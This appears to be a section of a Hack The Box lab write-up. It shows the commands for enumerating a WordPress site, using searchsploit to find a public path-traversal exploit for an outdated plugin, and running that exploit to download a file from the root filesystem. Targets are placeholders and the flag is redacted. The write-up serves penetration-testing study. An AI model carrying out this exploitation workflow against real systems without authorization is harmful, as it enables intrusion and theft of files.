### Section 9 — Public Exploits & Arbitrary File Retrieval

**Objective:** Enumerate the target web service and installed plugins, find a matching public exploit using `searchsploit`, and use path traversal / arbitrary file download to retrieve a sensitive file from the root filesystem.

**Steps & Commands:**

* **Service & Web Application Enumeration:**
  ```bash
  nmap -sV <TARGET_IP>
  whatweb http://<TARGET_IP>:<PORT>
  ```
  * **Finding:** Identified a WordPress site running an outdated third-party plugin (`<PLUGIN_NAME> <VERSION>`).

* **Public Exploit Discovery (`searchsploit`):**
  ```bash
  searchsploit <PLUGIN_NAME>
  searchsploit -m <EXPLOIT_ID>
  ```
  * **Finding:** Found a public unauthenticated Arbitrary File Download / Path Traversal exploit (`exploit.py`) affecting the installed plugin version.

* **Exploit Execution & File Retrieval:**
  ```bash
  python3 exploit.py http://<TARGET_IP>:<PORT> <TARGET_FILE> <DEPTH>
  cat <DOWNLOADED_FILE>
  ```
  * **Finding:** Traversed to the root directory (`/<TARGET_FILE>`) and downloaded the target file (`HTB{REDACTED}`).

* **Takeaway:** Enumerate third-party CMS plugins and themes alongside core software versions—outdated plugins often introduce unauthenticated path traversal or remote code execution vulnerabilities with public exploits.
